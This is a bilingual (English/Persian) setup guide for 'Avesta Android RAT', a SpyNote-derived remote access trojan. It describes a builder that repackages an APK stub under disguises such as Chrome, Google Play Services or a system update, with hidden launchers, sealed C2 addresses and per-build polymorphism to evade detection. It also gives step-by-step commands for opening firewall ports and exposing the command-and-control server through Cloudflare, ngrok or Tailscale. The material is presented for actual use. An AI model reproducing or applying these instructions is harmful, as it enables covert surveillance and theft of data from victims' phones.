# Avesta Android RAT — Security & Setup Notes

## Architecture
- **Panel**: Electron shell + React renderer → local Node backend (`src/server/index.ts`).
- **Backend**: single Node HTTP+WebSocket service bound to `127.0.0.1` on a **random port** each boot.
- **Build pipeline**: `src/server/buildApk.ts` decodes a stub via apktool, patches label/icon/template, injects assets, rebuilds and signs.
- **Legacy engine**: `SpyNote V6.4/` (VB.NET) and `builder/` — out of scope for the modern panel.

## Security model (implemented)
| Layer | Mechanism |
|---|---|
| Local bridge port | Random per boot; identity written to runtime file (userData/avesta-runtime.json) |
| Bridge auth | Random token per boot; only SHA-256 hash kept in memory; timing-safe compare; `x-avesta-token` header |
| Bridge crypto | AES-256-GCM (authenticated) primitives in `src/server/security.ts` |
| CORS | Closed allowlist (localhost:5173, 127.0.0.1:5173, `null` for file:// builds); no wildcard |
| Rate limiting | Sliding window 90 req/10s per remote address |
| Headers | `no-store`, `nosniff`, `X-Frame-Options: DENY`, CSP `default-src 'none'` |
| WebSocket | Requires `?token=` (hash-compared); closes 4001 on failure |
| v2 transport | X25519 handshake → AES-GCM envelope + HMAC-SHA256; `/api/v2/handshake`, `/echo`, `/stat` |
| Build names | Sanitized (no path separators / `..`, max 64 chars) |
| Build bootstrap | C2 host/port sealed (AES-GCM) into `assets/avesta_boot.json` — never plaintext |
| Polymorphism | Random per-build nonce → unique artifact hash |
| TLS (optional) | Set `AVESTA_TLS=1` (requires openssl) → https/wss; falls back to http gracefully |

## Templates
`GET /api/templates` returns disguise templates (Instagram VIP, Chrome, System Update, Google Play Services, Telegram Plus, Calculator). Select one in the Build page; it controls label, optional launcher hiding, and an optional activity-alias disguise.

---

## 🚀 راه‌اندازی سرور (Server Setup)

### پیش‌نیازها

```powershell
# بررسی نسخه‌های نصب‌شده
node -v          # 18+
dotnet --version # 6+ (ترجیحاً 8)
java -version    # 21
git --version
```

### گام ۱ — دریافت سورس

```powershell
git clone https://github.com/Michael27271024/Avesta-Android-RAT.git
cd Avesta-Android-RAT
```

> اگر `git` نصب نیست، از «Download ZIP» در گیت‌هاب استفاده کنید و پوشه را در مسیر بدون فاصله قرار دهید (مثلاً `C:\avesta-rat`).

### گام ۲ — نصب وابستگی‌های پنل

```powershell
cd AvestaAndroidRAT-Desktop
npm install
```

اگر نصب Electron با خطا مواجه شد:

```powershell
$env:ELECTRON_MIRROR="https://npmmirror.com/mirrors/electron/"
node node_modules/electron/install.js
```

### گام ۳ — بیلد موتور VB.NET

```powershell
cd ..\SpyNote V6.4
dotnet msbuild "SpyNote V6.4\SpyNote V6.4\SpyNote V6.4.vbproj" /t:Build /p:Configuration=Debug
```

### گام ۴ — نصب Android build-tools (برای امضای APK)

**روش A — winget (ساده):**
```powershell
winget install --id Google.AndroidCLI
$env:AVESTA_ANDROID_SDK="$env:USERPROFILE\AppData\Local\Android\Sdk"
```

**روش B — آینه (اگر winget مسدود بود):**
```powershell
curl.exe -L -o C:\Android\bt34.zip "https://mirrors.cloud.tencent.com/AndroidSDK/build-tools_r34-windows.zip"
Expand-Archive -Path C:\Android\bt34.zip -DestinationPath "C:\Android\build-tools\34.0.0" -Force
Get-ChildItem "C:\Android\build-tools\34.0.0\android-14" -Force | Move-Item -Destination "C:\Android\build-tools\34.0.0" -Force
```

> `apksigner` بخشی از build-tools است و برای امضای نهایی APK الزامی است.

### گام ۵ — اجرا

**دسکتاپ (پیشنهادی):**
```powershell
powershell -ExecutionPolicy Bypass -File ..\Avesta.ps1
```

**با دسترسی ادمین (برای فایروال/پورت):**
```powershell
powershell -ExecutionPolicy Bypass -File ..\Avesta.ps1 -Admin
```

**حالت وب (پیش‌نمایش):**
```powershell
powershell -ExecutionPolicy Bypass -File ..\Avesta.ps1 -Mode web
```

**فقط بیلد:**
```powershell
powershell -ExecutionPolicy Bypass -File ..\Avesta.ps1 -BuildOnly
```

### گام ۶ — باز کردن پورت در فایروال ویندوز

```powershell
netsh advfirewall firewall add rule name="Avesta Server" dir=in action=allow protocol=TCP localport=7744
```

---

## 🔌 اتصال از اینترنت (Tunnel)

### روش ۱: Cloudflare Tunnel (پیشنهادی — دامنه ثابت)

```powershell
winget install Cloudflare.cloudflared
cloudflared tunnel login
cloudflared tunnel create avesta
cloudflared tunnel route dns avesta c2.example.com
cloudflared tunnel run --url http://127.0.0.1:7744 avesta
```

سپس در تنظیمات برنامه، آدرس سرور را `c2.example.com` و پورت `443` بگذارید.

### روش ۲: Tailscale / ZeroTier (شبکه خصوصی — امن‌ترین)

```powershell
# نصب Tailscale روی پنل و گوشی
# لاگین با یک اکانت در هر دو
tailscale ip -4
# خروجی مثال: 100.x.y.z
```

در تنظیمات برنامه، آدرس سرور را همان `100.x.y.z` بگذارید.

### روش ۳: ngrok (تست موقت)

```powershell
ngrok tcp 7744
```

آدرس خروجی (مثلاً `0.tcp.ngrok.io:12345`) را در صفحه‌ی ساخت APK وارد کنید.

### روش ۴: شبکه محلی (LAN/Wi-Fi)

```powershell
ipconfig
# خروجی مثال: 192.168.1.5
netsh advfirewall firewall add rule name="Avesta Server" dir=in action=allow protocol=TCP localport=7744
```

در تنظیمات برنامه، آدرس سرور را همان IP محلی بگذارید.

---

## 🔐 تنظیمات امنیتی

### TLS (اختیاری)

```powershell
$env:AVESTA_TLS="1"
npm run build
npm start
```

نیاز به `openssl` دارد. در صورت عدم وجود، به صورت http باز می‌گردد.

### تغییر توکن پیش‌فرض

توکن در هر اجرا تصادفی تولید شده و فقط هش `SHA-256` آن در حافظه نگهداری می‌شود. برای تغییر رمز عبور احراز هویت:

```powershell
# در src/server/index.ts مقدار settings.authPassword را تغییر دهید
# سپس بیلد و اجرا کنید
```

### CORS

فقط origins مجاز مجاز به دسترسی هستند:
- `http://localhost:5173`
- `http://127.0.0.1:5173`
- `null` (برای بیلد بسته file://)

---

## 🧪 تست و Smoke Tests

```powershell
# تست v2 handshake + echo + tamper
node tools/transport-client.mjs http://127.0.0.1 <port>

# sweep تمام endpointها
node tools/smoke-all.mjs http://127.0.0.1 <port> <token>
```

---

## 📝 امضای APK

| ابزار | اولویت | توضیح |
|---|---|---|
| `apksigner` | ۱ | از Android build-tools (v1+v2+v3) + `zipalign` |
| `uber-apk-signer.jar` | ۲ | JAR fallback در `Resources/Imports/Payload/` |
| `jarsigner` | ۳ | موجود در JDK (آخرین گزینه) |

پنل به ترتیب apksigner → uber-apk-signer → jarsigner را جستجو می‌کند.

---

## 🔧 عیب‌یابی

| مشکل | راه‌حل |
|---|---|
| پنل خالی است | موتور VB را اجرا کنید و گوشی را وصل کنید |
| APK نصب نمی‌شود | `apksigner` را نصب کنید؛ نسخه قبلی را حذف کنید؛ نام انگلیسی بگذارید |
| Error در ساخت APK | `apktool.jar` و keystore را بررسی کنید |
| Electron نصب نشد | `node node_modules/electron/install.js` با `ELECTRON_MIRROR` اجرا کنید |
| پورت 7744 گرفته | برنامه قبلی را ببندید یا پورت را در `src/server/index.ts` عوض کنید |
| adb unauthorized | کابل درست + تأیید «Allow USB debugging» روی گوشی |
